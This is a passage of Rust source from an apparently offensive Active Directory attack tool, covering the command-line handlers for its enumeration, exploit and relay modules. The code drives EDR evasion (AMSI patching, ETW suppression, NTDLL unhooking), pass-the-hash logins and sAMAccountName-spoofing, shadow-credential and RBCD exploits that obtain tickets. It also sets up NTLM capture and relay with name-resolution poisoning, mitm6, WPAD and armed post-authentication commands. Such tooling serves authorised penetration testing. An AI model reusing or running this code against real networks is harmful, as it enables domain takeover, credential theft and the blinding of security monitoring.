        PowerViewAction::Gpos { name } => cmd_enum(cli, EnumTarget::Gpos, name, false).await,
        PowerViewAction::Policy => cmd_enum(cli, EnumTarget::Policy, None, false).await,
        PowerViewAction::Laps { computer } => {
            commands_impl::cmd_laps(cli, computer.as_deref()).await
        }
        PowerViewAction::Acls { sid } => cmd_acl(cli, AclAction::Enum { sid }).await,
        PowerViewAction::All => cmd_enum(cli, EnumTarget::All, None, false).await,
    }
}

#[derive(Clone, Copy)]
struct GuidEntry {
    guid: &'static str,
    name: &'static str,
    category: &'static str,
    maps_to: &'static str,
    note: &'static str,
}

const AD_GUIDS: &[GuidEntry] = &[
    GuidEntry {
        guid: "00299570-246d-11d0-a768-00aa006e0529",
        name: "User-Force-Change-Password",
        category: "ControlAccessRight",
        maps_to: "ForceChangePassword",
        note: "Lets the trustee reset a user password without knowing the current password.",
    },
    GuidEntry {
        guid: "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2",
        name: "DS-Replication-Get-Changes",
        category: "ControlAccessRight",
        maps_to: "GetChanges",
        note: "One of the replication rights required for DCSync-style secret replication.",
    },
    GuidEntry {
        guid: "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2",
        name: "DS-Replication-Get-Changes-All",
        category: "ControlAccessRight",
        maps_to: "GetChangesAll",
        note: "Pairs with Get-Changes for full secret replication impact.",
    },
    GuidEntry {
        guid: "89e95b76-444d-4c62-991a-0facbeda640c",
        name: "DS-Replication-Get-Changes-In-Filtered-Set",
        category: "ControlAccessRight",
        maps_to: "GetChangesInFilteredSet",
        note: "Filtered-set replication right; important on hardened domains and RODC-related paths.",
    },
    GuidEntry {
        guid: "bf9679c0-0de6-11d0-a285-00aa003049e2",
        name: "member",
        category: "AttributeSchema",
        maps_to: "AddMembers/WriteSelf",
        note: "WriteProperty(member) or validated self-membership can add principals to groups.",
    },
];

fn cmd_guid(action: GuidAction) -> i32 {
    match action {
        GuidAction::Resolve { value } => {
            let query = normalize_guid_query(&value);
            let matches: Vec<_> = AD_GUIDS
                .iter()
                .copied()
                .filter(|entry| guid_entry_matches(*entry, &query))
                .collect();
            if matches.is_empty() {
                banner::print_fail(&format!("No built-in GUID mapping found for '{}'", value));
                println!(
                    "Tip: use `ovt powerview acls` or `ovt acl enum` against LDAP to inspect live objectType GUIDs."
                );
                return 1;
            }
            for entry in matches {
                print_guid_entry(entry);
            }
            0
        }
        GuidAction::List { filter } => {
            let query = filter.as_deref().map(normalize_guid_query);
            for entry in AD_GUIDS
                .iter()
                .copied()
                .filter(|entry| query.as_ref().is_none_or(|q| guid_entry_matches(*entry, q)))
            {
                print_guid_entry(entry);
            }
            0
        }
    }
}

fn normalize_guid_query(value: &str) -> String {
    value
        .trim()
        .replace(['{', '}'], "")
        .replace([' ', '_'], "-")
        .to_ascii_lowercase()
}

fn guid_entry_matches(entry: GuidEntry, query: &str) -> bool {
    entry.guid.eq_ignore_ascii_case(query)
        || entry.name.to_ascii_lowercase().contains(query)
        || entry.category.to_ascii_lowercase().contains(query)
        || entry.maps_to.to_ascii_lowercase().contains(query)
}

fn print_guid_entry(entry: GuidEntry) {
    println!("{}", entry.name.bold().cyan());
    println!(" GUID: {}", entry.guid.yellow());
    println!(" Category: {}", entry.category);
    println!(" OVT edge: {}", entry.maps_to.green());
    println!(" Note: {}", entry.note);
}

// ----------------------------------------------------------
// cmd_cg -- Credential Guard Check
// ----------------------------------------------------------

async fn cmd_cg(cli: &Cli, target: &str) -> i32 {
    banner::print_module_banner("CREDENTIAL GUARD CHECK");

    let domain = cli.domain.as_deref().unwrap_or("unknown");
    println!(" {} Target: {}", ">".bright_black(), target.cyan());
    println!(" {} Domain: {}", ">".bright_black(), domain.cyan());

    use overthrone_core::postex::comprehensive_cg_check;

    // Establish SMB session for remote registry CG detection
    let mut smb_session = None;
    if let Some(ref user) = cli.username {
        if let Some(ref pass) = cli.password {
            match overthrone_core::proto::smb::SmbSession::connect(target, domain, user, pass).await
            {
                Ok(s) => {
                    println!(" {} SMB session established to {target}", "[+]".green());
                    smb_session = Some(s);
                }
                Err(e) => {
                    println!(" {} SMB connect (optional): {e}", ">".bright_black());
                }
            }
        } else if let Some(ref hash) = cli.nt_hash {
            match overthrone_core::proto::smb::SmbSession::connect_with_hash(
                target, domain, user, hash,
            )
            .await
            {
                Ok(s) => {
                    println!(
                        " {} SMB session established (PTH) to {target}",
                        "[+]".green()
                    );
                    smb_session = Some(s);
                }
                Err(e) => {
                    println!(" {} SMB PTH connect (optional): {e}", ">".bright_black());
                }
            }
        } else {
            println!(
                " {} SMB: no password or NT hash provided",
                ">".bright_black()
            );
        }
    } else {
        println!(" {} SMB: skipped (no --username)", ">".bright_black());
    }

    // Establish LDAP session for domain-level CG assessment
    let mut ldap_session = None;
    let has_hash = cli.nt_hash.is_some();
    let ldap_pass = cli
        .nt_hash
        .as_deref()
        .or(cli.password.as_deref())
        .unwrap_or("");
    if let Some(ref user) = cli.username {
        let ldap_user = if has_hash {
            format!("{domain}\\{user}")
        } else {
            user.clone()
        };
        match overthrone_core::proto::ldap::LdapSession::connect(
            target, domain, &ldap_user, ldap_pass, has_hash,
        )
        .await
        {
            Ok(s) => {
                println!(" {} LDAP session established to {target}", "[+]".green());
                ldap_session = Some(s);
            }
            Err(e) => {
                println!(" {} LDAP connect (optional): {e}", ">".bright_black());
            }
        }
    } else {
        println!(" {} LDAP: skipped (no --username)", ">".bright_black());
    }

    match comprehensive_cg_check(
        target,
        domain,
        smb_session.as_mut(),
        ldap_session.as_mut(),
        cli.username.as_deref(),
        cli.password.as_deref(),
    )
    .await
    {
        Ok(result) => {
            println!(
                " {} CG Status: {:?} (confidence: {:.1}%)",
                "[+]".green(),
                result.status,
                result.confidence * 100.0
            );
            println!(
                " {} Recommendation: {}",
                ">".bright_black(),
                result.recommendation
            );
            for finding in &result.findings {
                println!(" - {}", finding);
            }
            banner::print_success("Credential Guard check complete");
            0
        }
        Err(e) => {
            banner::print_fail(&format!("CG check failed: {}", e));
            1
        }
    }
}

// ----------------------------------------------------------
// cmd_edr -- EDR Assessment and Evasion
// ----------------------------------------------------------

async fn cmd_edr(_cli: &Cli, action: EdrAction) -> i32 {
    use overthrone_core::postex::{apply_stealth_profile, assess_edr_landscape};

    match action {
        EdrAction::Assess => {
            banner::print_module_banner("EDR ASSESSMENT");
            match assess_edr_landscape() {
                Ok(assessment) => {
                    println!(
                        " {} Products detected: {}",
                        ">".bright_black(),
                        assessment.detected_products.len()
                    );
                    for p in &assessment.detected_products {
                        println!(" - {:?}", p);
                    }
                    println!(
                        " {} NTDLL hooked: {}",
                        ">".bright_black(),
                        assessment.ntdll_hooked
                    );
                    println!(
                        " {} ETW active: {}",
                        ">".bright_black(),
                        assessment.etw_active
                    );
                    println!(
                        " {} AMSI loaded: {}",
                        ">".bright_black(),
                        assessment.amsi_loaded
                    );
                    println!(
                        " {} Recommendation: {:?}",
                        ">".bright_black(),
                        assessment.recommendation
                    );
                    for finding in &assessment.findings {
                        println!(" - {}", finding);
                    }
                    banner::print_success("EDR assessment complete");
                    return 0;
                }
                Err(e) => {
                    banner::print_fail(&format!("EDR assessment failed: {}", e));
                    return 1;
                }
            }
        }
        EdrAction::Evade => {
            banner::print_module_banner("EDR EVASION");

            match assess_edr_landscape() {
                Ok(assessment) => {
                    println!(
                        " {} Detected {} EDR product(s)",
                        ">".bright_black(),
                        assessment.detected_products.len()
                    );
                    match apply_stealth_profile(&assessment) {
                        Ok(stealth) => {
                            if stealth.success {
                                println!(
                                    " {} AMSI patched: {}",
                                    "[+]".green(),
                                    stealth.amsi_patched
                                );
                                println!(
                                    " {} ETW suppressed: {}",
                                    "[+]".green(),
                                    stealth.etw_suppressed
                                );
                                println!(
                                    " {} NTDLL unhooked: {}",
                                    "[+]".green(),
                                    stealth.ntdll_unhooked
                                );
                                banner::print_success("Evasion applied successfully");
                            } else {
                                banner::print_warn("Evasion applied with warnings");
                                for err in &stealth.errors {
                                    println!(" - {}", err);
                                }
                            }
                        }
                        Err(e) => {
                            banner::print_fail(&format!("Evasion failed: {}", e));
                            return 1;
                        }
                    }
                }
                Err(e) => {
                    banner::print_fail(&format!("EDR assessment failed: {}", e));
                    return 1;
                }
            }
        }
    }
    0
}

fn generate_temp_password() -> String {
    use rand::distr::SampleString;
    let mut rng = rand::rng();
    rand::distr::Alphanumeric.sample_string(&mut rng, 24)
}

// cmd_exploit -- CVE Exploit handler
async fn cmd_exploit(cli: &Cli, action: ExploitAction) -> i32 {
    use overthrone_core::postex::cves;

    let domain = match cli.domain.as_deref() {
        Some(d) => d.to_string(),
        None => {
            banner::print_fail("--domain is required");
            return 1;
        }
    };
    let dc_ip = match cli.dc_host.as_deref() {
        Some(d) => d.to_string(),
        None => {
            banner::print_fail("--dc-ip is required");
            return 1;
        }
    };
    let username = match cli.username.as_deref() {
        Some(u) => u.to_string(),
        None => {
            banner::print_fail("--username is required");
            return 1;
        }
    };
    let has_hash = cli.nt_hash.is_some();
    let ldap_pass = cli
        .nt_hash
        .as_deref()
        .or(cli.password.as_deref())
        .unwrap_or("");

    let ldap_user = if has_hash {
        format!("{}\\{}", domain, username)
    } else {
        username.clone()
    };

    // Newer hunter-backed CVE modules manage their own LDAP sessions and run
    // before the shared LDAP connect below.
    #[cfg(feature = "hunter")]
    match &action {
        ExploitAction::SmsaHijack {
            victim_smsa,
            victim_host,
            new_host,
            container,
            exploit,
            no_cleanup,
        } => {
            banner::print_module_banner("CVE-2026-118148 -- sMSA Link Hijack / SPN Jacking");
            println!(" {} Target DC: {}", ">".bright_black(), dc_ip.cyan());
            println!(
                " {} Mode: {}",
                ">".bright_black(),
                if *exploit {
                    "EXPLOIT"
                } else {
                    "assessment (dry-run)"
                }
            );
            let config = overthrone_hunter::attacks::SmsaHijackConfig {
                dc_ip: dc_ip.clone(),
                domain: domain.clone(),
                username: username.clone(),
                secret: ldap_pass.to_string(),
                use_hash: has_hash,
                use_ldaps: false,
                victim_smsa: victim_smsa.clone(),
                victim_host: victim_host.clone(),
                new_host: new_host.clone(),
                target_container: container.clone(),
                dry_run: !*exploit,
                cleanup: !*no_cleanup,
            };
            match overthrone_hunter::attacks::exploit_smsa_hijack(&config).await {
                Ok(result) => {
                    for line in &result.log {
                        println!("  {line}");
                    }
                    if result.chain_complete || result.ticket_obtained {
                        banner::print_success("sMSA hijack chain completed");
                    } else if result.vulnerable {
                        banner::print_warn("sMSA exposure found -- not exploited");
                    } else {
                        banner::print_info("No exploitable sMSA exposure found");
                    }
                    return 0;
                }
                Err(e) => {
                    banner::print_fail(&format!("sMSA hijack failed: {e}"));
                    return 1;
                }
            }
        }
        ExploitAction::LdapSigningBypass { timeout } => {
            banner::print_module_banner("CVE-2026-70229 -- LDAP Signing Bypass via Reauth");
            println!(" {} Target DC: {}", ">".bright_black(), dc_ip.cyan());
            let config = overthrone_hunter::attacks::LdapSigningBypassConfig {
                target_dc: dc_ip.clone(),
                domain: domain.clone(),
                username: username.clone(),
                secret: ldap_pass.to_string(),
                use_hash: has_hash,
                timeout: *timeout,
            };
            let result = overthrone_hunter::attacks::assess_ldap_signing_bypass(&config).await;
            for line in &result.log {
                println!("  {line}");
            }
            if !result.next_steps.is_empty() {
                println!("\n  Operator steps:");
                for step in &result.next_steps {
                    println!("    {step}");
                }
            }
            if result.vulnerable {
                banner::print_warn(
                    "Target may be exposed to CVE-2026-70229 (patch-level dependent)",
                );
            } else {
                banner::print_info("Target not exposed or LDAP 389/TCP closed");
            }
            return 0;
        }
        _ => {}
    }

    let mut ldap = match overthrone_core::proto::ldap::LdapSession::connect(
        &dc_ip, &domain, &ldap_user, ldap_pass, has_hash,
    )
    .await
    {
        Ok(s) => s,
        Err(e) => {
            banner::print_fail(&format!("LDAP connect to {dc_ip} for {domain} failed: {e}"));
            return 1;
        }
    };

    match action {
        ExploitAction::SamNameSpoof { dc_sam, password } => {
            banner::print_module_banner("CVE-2021-42278/42287 -- sAMAccountName Spoofing");
            println!(" {} Target DC: {}", ">".bright_black(), dc_sam.cyan());
            let password = password.unwrap_or_else(generate_temp_password);
            println!(
                " {} Password: {}",
                ">".bright_black(),
                password.bright_black()
            );

            match cves::exploit_samname_spoof(&mut ldap, &dc_ip, &domain, &dc_sam, &password).await
            {
                Ok(result) => {
                    banner::print_success(&format!("TGT obtained for {}", dc_sam));
                    println!(" {} Computer DN: {}", "[+]".green(), result.computer_dn);
                    println!(
                        " {} Session key: {} bytes",
                        ">".bright_black(),
                        result.session_key.len()
                    );
                    banner::print_warn(
                        "Run `ovt exploit cleanup samname-spoof --computer-dn <DN>` to clean up",
                    );
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("sAMAccountName spoof of {dc_sam} failed: {e}"));
                    1
                }
            }
        }
        ExploitAction::ShadowCred { target_dn } => {
            banner::print_module_banner("Shadow Credentials -- PKINIT Auth");
            println!(" {} Target DN: {}", ">".bright_black(), target_dn.cyan());

            // Derive a Kerberos username from the DN (first CN= component).
            let target_user = target_dn
                .split(',')
                .find(|p| p.trim_start_matches(' ').starts_with("CN="))
                .map(|p| {
                    p.trim_start_matches(' ')
                        .trim_start_matches("CN=")
                        .to_string()
                })
                .unwrap_or_else(|| target_dn.to_string());

            match cves::try_exploit_shadow_credentials(
                &mut ldap,
                &dc_ip,
                &domain,
                &target_dn,
                &target_user,
            )
            .await
            {
                Ok(result) => {
                    banner::print_success(&format!("TGT obtained for {target_dn}"));
                    println!(
                        " {} Cert: {} bytes",
                        ">".bright_black(),
                        result.certificate.len()
                    );
                    println!(
                        " {} Key: {} bytes",
                        ">".bright_black(),
                        result.private_key.len()
                    );
                    println!(" {} TGT: {} bytes", ">".bright_black(), result.tgt.len());
                    banner::print_warn(
                        "Run `ovt exploit cleanup shadow-cred --target-dn <DN>` to clean up",
                    );
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("Shadow credentials on {target_dn} failed: {e}"));
                    1
                }
            }
        }
        ExploitAction::Rbcd {
            target_dn,
            attacker,
            password,
        } => {
            banner::print_module_banner("RBCD -- Resource-Based Constrained Delegation");
            println!(" {} Target DN: {}", ">".bright_black(), target_dn.cyan());
            println!(" {} Attacker: {}", ">".bright_black(), attacker.cyan());
            let password = password.unwrap_or_else(generate_temp_password);
            println!(
                " {} Password: {}",
                ">".bright_black(),
                password.bright_black()
            );

            match cves::exploit_rbcd(&mut ldap, &dc_ip, &domain, &target_dn, &attacker, &password)
                .await
            {
                Ok(result) => {
                    banner::print_success(&format!(
                        "RBCD set -- {attacker} can now impersonate any user to {target_dn}"
                    ));
                    println!(
                        " {} Attacker SID: {}",
                        ">".bright_black(),
                        result.attacker_sid
                    );
                    banner::print_warn(
                        "Run `ovt exploit cleanup rbcd --target-dn <DN>` to clean up",
                    );
                    0
                }
                Err(e) => {
                    banner::print_fail(&format!("RBCD on {target_dn} for {attacker} failed: {e}"));
                    1
                }
            }
        }
        ExploitAction::Cleanup {
            artifact,
            target_dn,
            computer_dn,
        } => {
            banner::print_module_banner("Exploit Cleanup");
            match artifact {
                CleanupTarget::SamNameSpoof => {
                    if let Some(dn) = computer_dn {
                        match cves::cleanup_samname_spoof(&mut ldap, &dn).await {
                            Ok(_) => {
                                banner::print_success("Spoofed computer removed");
                                0
                            }
                            Err(e) => {
                                banner::print_fail(&format!(
                                    "Cleanup samname-spoof on {dn} failed: {e}"
                                ));
                                1
                            }
                        }
                    } else {
                        banner::print_fail("--computer-dn is required for samname-spoof cleanup");
                        1
                    }
                }
                CleanupTarget::ShadowCred => {
                    if let Some(dn) = target_dn {
                        match cves::cleanup_shadow_credentials(&mut ldap, &dn).await {
                            Ok(_) => {
                                banner::print_success("KeyCredentialLink removed");
                                0
                            }
                            Err(e) => {
                                banner::print_fail(&format!(
                                    "Cleanup shadow-cred on {dn} failed: {e}"
                                ));
                                1
                            }
                        }
                    } else {
                        banner::print_fail("--target-dn is required for shadow-cred cleanup");
                        1
                    }
                }
                CleanupTarget::Rbcd => {
                    if let Some(dn) = target_dn {
                        match cves::cleanup_rbcd(&mut ldap, &dn).await {
                            Ok(_) => {
                                banner::print_success("RBCD delegation removed");
                                0
                            }
                            Err(e) => {
                                banner::print_fail(&format!("Cleanup rbcd on {dn} failed: {e}"));
                                1
                            }
                        }
                    } else {
                        banner::print_fail("--target-dn is required for rbcd cleanup");
                        1
                    }
                }
            }
        }
        #[cfg(feature = "hunter")]
        ExploitAction::SmsaHijack { .. } | ExploitAction::LdapSigningBypass { .. } => {
            // Handled above before the shared LDAP connection.
            0
        }
    }
}

/// Load mTLS identity from optional cert/key file paths and build a TlsConfig.
/// Returns `None` when both paths are `None`, or a loaded `TlsConfig` with
/// Build optional coercion credentials from CLI flags.
/// Returns `Some(CoerceCreds)` when both user and password are provided.
fn build_coerce_creds(
    domain: Option<String>,
    user: Option<String>,
    password: Option<String>,
) -> Option<overthrone_core::proto::coerce::CoerceCreds> {
    match (user, password) {
        (Some(u), Some(p)) => Some(overthrone_core::proto::coerce::CoerceCreds {
            domain: domain.unwrap_or_else(|| ".".to_string()),
            username: u,
            password: p,
        }),
        _ => None,
    }
}

/// Load TLS configuration from optional PEM file paths with
/// the specified verification mode and optional client identity.
/// Errors if only one is provided or file loading fails.
fn load_tls_config(
    cert_path: Option<&str>,
    key_path: Option<&str>,
    tls_verify: bool,
) -> Result<Option<overthrone_relay::tls::TlsConfig>, String> {
    let verification_mode = if tls_verify {
        overthrone_relay::tls::TlsVerificationMode::VerifyServerCert
    } else {
        overthrone_relay::tls::TlsVerificationMode::AcceptAll
    };
    match (cert_path, key_path) {
        (Some(cert), Some(key)) => {
            let identity = overthrone_relay::tls::TlsIdentity::load(cert, key).map_err(|e| {
                format!(
                    "Failed to load TLS identity (cert={:?}, key={:?}): {e}",
                    cert, key
                )
            })?;
            Ok(Some(overthrone_relay::tls::TlsConfig {
                verification_mode,
                identity: Some(identity),
            }))
        }
        (Some(_), None) => Err("--tls-client-cert requires --tls-client-key".into()),
        (None, Some(_)) => Err("--tls-client-key requires --tls-client-cert".into()),
        (None, None) => {
            if tls_verify {
                Ok(Some(overthrone_relay::tls::TlsConfig {
                    verification_mode: overthrone_relay::tls::TlsVerificationMode::VerifyServerCert,
                    identity: None,
                }))
            } else {
                Ok(None)
            }
        }
    }
}

/// Parse a 16-character hex string into an 8-byte NTLM challenge.
fn parse_hex_challenge(s: &str) -> Result<[u8; 8], String> {
    let s = s.trim();
    if s.len() != 16 {
        return Err(format!(
            "challenge must be 16 hex characters, got {} characters",
            s.len()
        ));
    }
    let bytes = hex::decode(s).map_err(|e| format!("invalid hex challenge: {e}"))?;
    bytes
        .try_into()
        .map_err(|_| "challenge did not decode to 8 bytes".to_string())
}

/// Parse relay target strings in `protocol://host:port` or `host:port` format.
/// Supports protocols: smb, http, https, ldap, ldaps, mssql, msmq, smtp, exchange.
fn parse_relay_targets(targets: &[String]) -> Vec<overthrone_relay::RelayTarget> {
    use overthrone_relay::{Protocol, RelayTarget};
    use std::net::SocketAddr;

    targets
        .iter()
        .filter_map(|t| {
            let (protocol_prefix, rest) = if let Some(idx) = t.find("://") {
                let proto = &t[..idx].to_lowercase();
                let rest = &t[idx + 3..];
                let protocol = match proto.as_str() {
                    "smb" => Protocol::Smb,
                    "http" => Protocol::Http,
                    "https" => Protocol::Https,
                    "ldap" => Protocol::Ldap,
                    "ldaps" => Protocol::Ldaps,
                    "mssql" => Protocol::Mssql,
                    "msmq" => Protocol::Msmq,
                    "smtp" => Protocol::Smtp,
                    "imap" => Protocol::Imap,
                    "exchange" => Protocol::Exchange,
                    _ => return None,
                };
                (Some(protocol), rest)
            } else {
                (None, t.as_str())
            };
            let parts: Vec<&str> = rest.split(':').collect();
            let ip = parts[0].to_string();
            let port = parts
                .get(1)
                .and_then(|p| p.parse().ok())
                .unwrap_or(match protocol_prefix {
                    Some(Protocol::Smb) => 445,
                    Some(Protocol::Https) => 443,
                    Some(Protocol::Ldaps) => 636,
                    Some(Protocol::Mssql) => 1433,
                    Some(Protocol::Msmq) => 1801,
                    Some(Protocol::Smtp) => 587,
                    Some(Protocol::Imap) => 143,
                    _ => 80,
                });
            let addr: SocketAddr = format!("{}:{}", ip, port).parse().ok()?;
            let protocol = protocol_prefix.unwrap_or(match port {
                443 => Protocol::Https,
                445 => Protocol::Smb,
                389 | 636 => Protocol::Ldap,
                25 | 587 => Protocol::Smtp,
                143 => Protocol::Imap,
                _ => Protocol::Smb,
            });
            Some(RelayTarget {
                address: addr,
                protocol,
                username: None,
            })
        })
        .collect()
}

// cmd_ntlm
#[cfg(feature = "relay")]
async fn cmd_ntlm(cli: &Cli, action: NtlmAction) -> i32 {
    use overthrone_relay::{Protocol, RelayController, RelayControllerConfig, RelayTarget};
    use std::net::SocketAddr;

    banner::print_module_banner("NTLM RELAY");

    match action {
        NtlmAction::Capture {
            interface,
            port: _,
            no_poison,
            mitm6,
            mdns,
            llmnr,
            nbtns,
            analyze,
            poison_ip,
            wpad,
            socks5_proxy,
        } => {
            println!(
                "{} Starting NTLM capture on {}{}{}{}{}",
                "".bright_black(),
                interface.cyan(),
                if no_poison {
                    " (relay-only / no poison)"
                } else {
                    ""
                },
                if analyze { " (analyze-only)" } else { "" },
                if wpad.is_some() {
                    " (WPAD enabled)"
                } else {
                    ""
                },
                if mdns { " (mDNS enabled)" } else { "" },
            );

            let wpad_config = wpad.map(overthrone_relay::WpadConfig::new);

            let config = RelayControllerConfig {
                interface: interface.clone(),
                llmnr,
                nbtns,
                mdns,
                mitm6,
                responder: true,
                relay_targets: vec![],
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison,
                ldap_signing_bypass: true,
                tls_config: None,
                auto_coerce_targets: Vec::new(),
                auto_coerce_listener: None,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: None,
                tls_relay_config: None,
                analyze_only: analyze,
                poison_ip,
                wpad_config,
                post_auth_command: None,
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        banner::print_success("NTLM capture started");
                        banner::print_info("Press Ctrl+C to stop");
                        tokio::select! {
                            _ = tokio::signal::ctrl_c() => {
                                banner::print_info("Shutting down NTLM capture...");
                                let _ = controller.stop().await;
                                0
                            }
                        }
                    }
                    Err(e) => {
                        banner::print_fail(&format!("Capture failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::Relay {
            targets,
            port: _,
            command,
            no_poison,
            mitm6,
            ldap_signing_bypass,
            auto_coerce_targets,
            auto_coerce_listener,
            auto_coerce_domain,
            auto_coerce_user,
            auto_coerce_password,
            tls_client_cert,
            tls_client_key,
            tls_verify,
            socks5_proxy,
        } => {
            println!(
                "{} Starting NTLM relay to {} targets {}",
                "dYZ_".bright_black(),
                targets.join(", ").cyan(),
                if no_poison { "(relay-only)" } else { "" }
            );

            let tls_config = match load_tls_config(
                tls_client_cert.as_deref(),
                tls_client_key.as_deref(),
                tls_verify,
            ) {
                Ok(id) => id,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            let relay_targets: Vec<RelayTarget> = parse_relay_targets(&targets);
            if relay_targets.is_empty() {
                banner::print_fail("No valid relay targets specified");
                return 1;
            }

            let armed_command = command.clone();
            let config = RelayControllerConfig {
                interface: "0.0.0.0".to_string(),
                llmnr: true,
                nbtns: true,
                mdns: false,
                mitm6,
                responder: true,
                relay_targets,
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison,
                ldap_signing_bypass,
                tls_config,
                auto_coerce_targets,
                auto_coerce_listener,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: build_coerce_creds(
                    auto_coerce_domain,
                    auto_coerce_user,
                    auto_coerce_password,
                ),
                tls_relay_config: None,
                analyze_only: false,
                poison_ip: None,
                wpad_config: None,
                post_auth_command: command,
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        banner::print_success("HTTP relay started");
                        if let Some(cmd) = armed_command {
                            println!(
                                "{} Post-auth command armed: {}",
                                "!".bright_black(),
                                cmd.yellow()
                            );
                        }
                        0
                    }
                    Err(e) => {
                        banner::print_fail(&format!("HTTP relay failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::SmbRelay {
            targets,
            port: _,
            command,
            mitm6,
            ldap_signing_bypass,
            auto_coerce_targets,
            auto_coerce_listener,
            auto_coerce_domain,
            auto_coerce_user,
            auto_coerce_password,
            tls_client_cert,
            tls_client_key,
            tls_verify,
            socks5_proxy,
        } => {
            println!(
                "{} Starting SMB relay to {} targets",
                "dYZ_".bright_black(),
                targets.join(", ").cyan()
            );

            let tls_config = match load_tls_config(
                tls_client_cert.as_deref(),
                tls_client_key.as_deref(),
                tls_verify,
            ) {
                Ok(id) => id,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            let relay_targets: Vec<RelayTarget> = targets
                .iter()
                .filter_map(|t| {
                    let parts: Vec<&str> = t.split(':').collect();
                    let ip = parts[0].to_string();
                    let port = parts.get(1).and_then(|p| p.parse().ok()).unwrap_or(445);
                    let addr: SocketAddr = format!("{}:{}", ip, port).parse().ok()?;
                    Some(RelayTarget {
                        address: addr,
                        protocol: Protocol::Smb,
                        username: None,
                    })
                })
                .collect();
            let armed_command = command.clone();
            let config = RelayControllerConfig {
                interface: "0.0.0.0".to_string(),
                llmnr: true,
                nbtns: true,
                mdns: false,
                mitm6,
                responder: true,
                relay_targets,
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison: false,
                ldap_signing_bypass,
                tls_config,
                auto_coerce_targets,
                auto_coerce_listener,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: build_coerce_creds(
                    auto_coerce_domain,
                    auto_coerce_user,
                    auto_coerce_password,
                ),
                tls_relay_config: None,
                analyze_only: false,
                poison_ip: None,
                wpad_config: None,
                post_auth_command: command,
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        if let Some(cmd) = armed_command {
                            println!(
                                "{} Post-auth command armed: {}",
                                "s".bright_black(),
                                cmd.yellow()
                            );
                        }
                        banner::print_success("SMB relay started");
                        0
                    }
                    Err(e) => {
                        banner::print_fail(&format!("SMB relay failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::HttpRelay {
            targets,
            port: _,
            command,
            mitm6,
            ldap_signing_bypass,
            auto_coerce_targets,
            auto_coerce_listener,
            auto_coerce_domain,
            auto_coerce_user,
            auto_coerce_password,
            tls_client_cert,
            tls_client_key,
            tls_verify,
            socks5_proxy,
        } => {
            println!(
                "{} Starting HTTP relay to {} targets",
                "dYZ_".bright_black(),
                targets.join(", ").cyan()
            );

            let tls_config = match load_tls_config(
                tls_client_cert.as_deref(),
                tls_client_key.as_deref(),
                tls_verify,
            ) {
                Ok(id) => id,
                Err(e) => {
                    banner::print_fail(&e);
                    return 1;
                }
            };

            let relay_targets: Vec<RelayTarget> = targets
                .iter()
                .filter_map(|t| {
                    let parts: Vec<&str> = t.split(':').collect();
                    let ip = parts[0].to_string();
                    let port = parts.get(1).and_then(|p| p.parse().ok()).unwrap_or(80);
                    let addr: SocketAddr = format!("{}:{}", ip, port).parse().ok()?;
                    Some(RelayTarget {
                        address: addr,
                        protocol: if port == 443 {
                            Protocol::Https
                        } else {
                            Protocol::Http
                        },
                        username: None,
                    })
                })
                .collect();
            let armed_command = command.clone();
            let config = RelayControllerConfig {
                interface: "0.0.0.0".to_string(),
                llmnr: true,
                nbtns: true,
                mdns: false,
                mitm6,
                responder: true,
                relay_targets,
                challenge: None,
                wpad_script: None,
                downgrade_auth: false,
                no_poison: false,
                ldap_signing_bypass,
                tls_config,
                auto_coerce_targets,
                auto_coerce_listener,
                socks5_proxy,
                http_relay_config: None,
                auto_coerce_parallel: false,
                auto_coerce_mode: "all".to_string(),
                auto_coerce_max_retries: 1,
                auto_coerce_credentials: build_coerce_creds(
                    auto_coerce_domain,
                    auto_coerce_user,
                    auto_coerce_password,
                ),
                tls_relay_config: None,
                analyze_only: false,
                poison_ip: None,
                wpad_config: None,
                post_auth_command: command,
            };
            let mut controller = RelayController::new(config);
            match controller.initialize().await {
                Ok(_) => match controller.start().await {
                    Ok(_) => {
                        if let Some(cmd) = armed_command {
                            println!(
                                "{} Post-auth command armed: {}",
                                "s".bright_black(),
                                cmd.yellow()
                            );
                        }
                        banner::print_success("HTTP relay started");
                        0
                    }
                    Err(e) => {
                        banner::print_fail(&format!("HTTP relay failed: {}", e));
                        1
                    }
                },
                Err(e) => {
                    banner::print_fail(&format!("Controller init failed: {}", e));
                    1
                }
            }
        }
        NtlmAction::HttpAsymmetric {
            targets,
            port,
            interface,
            socks5_proxy,
        } => {
            println!(
                "{} Starting HTTP asymmetric relay on {}:{} with {} targets",
                "dYZ_".bright_black(),
                interface.cyan(),
                port,
                targets.len()
            );

            use overthrone_relay::http_asymmetric::{HttpAsymmetricConfig, HttpAsymmetricRelay};
            use overthrone_relay::{Protocol, RelayTarget};
            use std::net::SocketAddr;

            let relay_targets: Vec<RelayTarget> = targets
                .iter()
                .filter_map(|t| {
